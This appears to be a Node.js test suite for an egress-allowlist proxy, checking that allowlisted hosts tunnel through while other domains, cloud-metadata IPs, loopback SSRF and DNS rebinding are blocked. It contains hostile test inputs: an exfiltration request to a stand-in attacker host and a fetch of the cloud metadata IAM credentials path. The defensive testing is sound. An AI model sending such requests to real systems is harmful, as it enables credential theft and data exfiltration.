// Tests for the Gate 1 egress-allowlist proxy. Run: node --test spike/clean-room/*.test.mjs
// Hermetic by default (a local upstream stands in for the allowlisted API host via an injected DNS lookup).
// Set CLEAN_ROOM_LIVE_NET=1 to also tunnel to the real api.anthropic.com:443 through the proxy.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import net from 'node:net';
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { startEgressProxy, checkTarget, isPrivateAddress, BLOCK_CODE } from './egress-proxy.mjs';

let upstream, upstreamPort, dir;
before(async () => {
  dir = mkdtempSync(path.join(os.tmpdir(), 'egress-test-'));
  upstream = http.createServer((req, res) => res.end(`upstream-ok ${req.method} ${req.url}`));
  await new Promise((r) => upstream.listen(0, '127.0.0.1', r));
  upstreamPort = upstream.address().port;
});
after(async () => {
  await new Promise((r) => upstream.close(r));
  rmSync(dir, { recursive: true, force: true });
});

/** Fake DNS: allowed.test -> the local upstream; rebind.test -> cloud metadata IP. */
const fakeLookup = async (h) => ({ 'allowed.test': '127.0.0.1', 'rebind.test': '169.254.169.254', 'api.anthropic.com': '127.0.0.1' }[h] ?? '203.0.113.10');

async function withProxy(opts, fn) {
  const logFile = path.join(dir, `egress-${Math.random().toString(36).slice(2)}.ndjson`);
  const proxy = await startEgressProxy({ logFile, lookup: fakeLookup, ...opts });
  try { return await fn(proxy, logFile); } finally { await proxy.close(); }
}

/** Sends a raw CONNECT; on 200 it speaks HTTP/1.0 through the tunnel and returns the tunneled reply. */
function connectVia(proxy, authority) {
  return new Promise((resolve, reject) => {
    const sock = net.connect(proxy.port, '127.0.0.1', () => sock.write(`CONNECT ${authority} HTTP/1.1\r\nHost: ${authority}\r\n\r\n`));
    let buf = '', tunneled = false;
    sock.on('data', (d) => {
      buf += d;
      if (!tunneled && buf.startsWith('HTTP/1.1 200')) {
        tunneled = true;
        buf = '';
        sock.write('GET /probe HTTP/1.0\r\nHost: allowed.test\r\n\r\n');
      }
    });
    sock.on('end', () => resolve({ status: Number((tunneled ? '200' : buf.slice(9, 12))), body: buf }));
    sock.on('error', reject);
  });
}

function httpVia(proxy, absoluteUrl) {
  return new Promise((resolve, reject) => {
    const req = http.request({ host: '127.0.0.1', port: proxy.port, method: 'GET', path: absoluteUrl }, (res) => {
      let body = '';
      res.on('data', (d) => { body += d; });
      res.on('end', () => resolve({ status: res.statusCode, body, headers: res.headers }));
    });
    req.on('error', reject);
    req.end();
  });
}

const readLog = (file) => readFileSync(file, 'utf8').trim().split('\n').map((l) => JSON.parse(l));

test('(a) allowlisted host: CONNECT tunnel succeeds and is logged allowed:true', async () => {
  await withProxy({ allowHosts: ['allowed.test'], allowPorts: [upstreamPort], allowPrivateUpstream: true }, async (proxy, logFile) => {
    const r = await connectVia(proxy, `allowed.test:${upstreamPort}`);
    assert.equal(r.status, 200);
    assert.match(r.body, /upstream-ok GET \/probe/);
    const [rec] = readLog(logFile);
    assert.deepEqual(Object.keys(rec), ['ts', 'method', 'host', 'port', 'allowed', 'reason']);
    assert.equal(rec.method, 'CONNECT');
    assert.equal(rec.host, 'allowed.test');
    assert.equal(rec.port, upstreamPort);
    assert.equal(rec.allowed, true);
    assert.match(rec.reason, /^ALLOWLISTED:allowed\.test$/);
  });
});

test('(a) allowlisted host: plain HTTP forward request succeeds', async () => {
  await withProxy({ allowHosts: ['allowed.test'], allowPorts: [upstreamPort], allowPrivateUpstream: true }, async (proxy, logFile) => {
    const r = await httpVia(proxy, `http://allowed.test:${upstreamPort}/v1/x?y=1`);
    assert.equal(r.status, 200);
    assert.equal(r.body, 'upstream-ok GET /v1/x?y=1');
    assert.equal(readLog(logFile)[0].allowed, true);
  });
});

test('(b) non-allowlisted domain returns 403 EGRESS_BLOCKED and logs allowed:false', async () => {
  await withProxy({ allowHosts: ['api.anthropic.com'] }, async (proxy, logFile) => {
    const c = await connectVia(proxy, 'evil.example:443');
    assert.equal(c.status, 403);
    assert.match(c.body, new RegExp(BLOCK_CODE));
    const h = await httpVia(proxy, 'http://evil.example/exfil?d=secret');
    assert.equal(h.status, 403);
    assert.equal(h.headers['x-egress-blocked'], BLOCK_CODE);
    const recs = readLog(logFile);
    assert.equal(recs.length, 2);
    for (const rec of recs) {
      assert.equal(rec.host, 'evil.example');
      assert.equal(rec.allowed, false);
      assert.equal(rec.reason, `${BLOCK_CODE}:not-allowlisted`);
    }
    assert.equal(proxy.summary().blockedEgressCount, 2);
  });
});

test('(c) cloud metadata IP 169.254.169.254 is blocked (CONNECT + HTTP) and logged', async () => {
  await withProxy({ allowHosts: ['api.anthropic.com', '169.254.169.254'] }, async (proxy, logFile) => {
    const c = await connectVia(proxy, '169.254.169.254:443');
    assert.equal(c.status, 403);
    const h = await httpVia(proxy, 'http://169.254.169.254/latest/meta-data/iam/security-credentials/');
    assert.equal(h.status, 403);
    const recs = readLog(logFile);
    assert.equal(recs.length, 2);
    for (const rec of recs) {
      assert.equal(rec.host, '169.254.169.254');
      assert.equal(rec.allowed, false);
      assert.equal(rec.reason, `${BLOCK_CODE}:ip-literal`); // IP literals are refused even if listed
    }
  });
});

test('loopback / localhost SSRF attempts are blocked', async () => {
  await withProxy({ allowHosts: ['localhost', '127.0.0.1'] }, async (proxy, logFile) => {
    for (const target of ['localhost:443', '127.0.0.1:443', '[::1]:443', 'metadata.localhost:443']) {
      assert.equal((await connectVia(proxy, target)).status, 403, target);
    }
    assert.ok(readLog(logFile).every((r) => r.allowed === false));
  });
});

test('DNS rebinding: allowlisted name resolving to a private/metadata IP is blocked', async () => {
  await withProxy({ allowHosts: ['rebind.test'] }, async (proxy, logFile) => {
    assert.equal((await connectVia(proxy, 'rebind.test:443')).status, 403);
    assert.equal(readLog(logFile)[0].reason, `${BLOCK_CODE}:resolved-private:169.254.169.254`);
  });
});

test('checkTarget: exact match, explicit *.suffix, apex/lookalike rejection, port allowlist', () => {
  const allow = ['api.anthropic.com', '*.googleapis.com'];
  assert.equal(checkTarget('API.Anthropic.com.', 443, allow).allowed, true);
  assert.equal(checkTarget('us-central1-aiplatform.googleapis.com', 443, allow).allowed, true);
  assert.equal(checkTarget('googleapis.com', 443, allow).allowed, false);
  assert.equal(checkTarget('evilgoogleapis.com', 443, allow).allowed, false);
  assert.equal(checkTarget('api.anthropic.com.evil.example', 443, allow).allowed, false);
  assert.equal(checkTarget('anthropic.com', 443, allow).allowed, false);
  assert.equal(checkTarget('api.anthropic.com', 22, allow).reason, `${BLOCK_CODE}:port-not-allowed`);
  assert.equal(checkTarget('', 443, allow).allowed, false);
});

test('isPrivateAddress covers metadata, RFC1918, loopback, CGNAT, IPv6 ULA/link-local and v4-mapped', () => {
  for (const ip of ['169.254.169.254', '10.0.0.1', '172.16.5.4', '192.168.1.1', '127.0.0.1', '100.64.0.1', '0.0.0.0', '::1', 'fd00::1', 'fe80::1', '::ffff:169.254.169.254']) {
    assert.equal(isPrivateAddress(ip), true, ip);
  }
  for (const ip of ['8.8.8.8', '160.79.104.10', '2607:f8b0::1']) assert.equal(isPrivateAddress(ip), false, ip);
});

test('live: CONNECT to the real api.anthropic.com:443 through the proxy', { skip: process.env.CLEAN_ROOM_LIVE_NET !== '1' && 'set CLEAN_ROOM_LIVE_NET=1' }, async () => {
  const proxy = await startEgressProxy({ allowHosts: ['api.anthropic.com'] });
  try {
    const status = await new Promise((resolve, reject) => {
      const sock = net.connect(proxy.port, '127.0.0.1', () => sock.write('CONNECT api.anthropic.com:443 HTTP/1.1\r\nHost: api.anthropic.com:443\r\n\r\n'));
      sock.once('data', (d) => { resolve(Number(String(d).slice(9, 12))); sock.destroy(); });
      sock.on('error', reject);
    });
    assert.equal(status, 200);
    assert.equal(proxy.summary().blockedEgressCount, 0);
  } finally { await proxy.close(); }
});
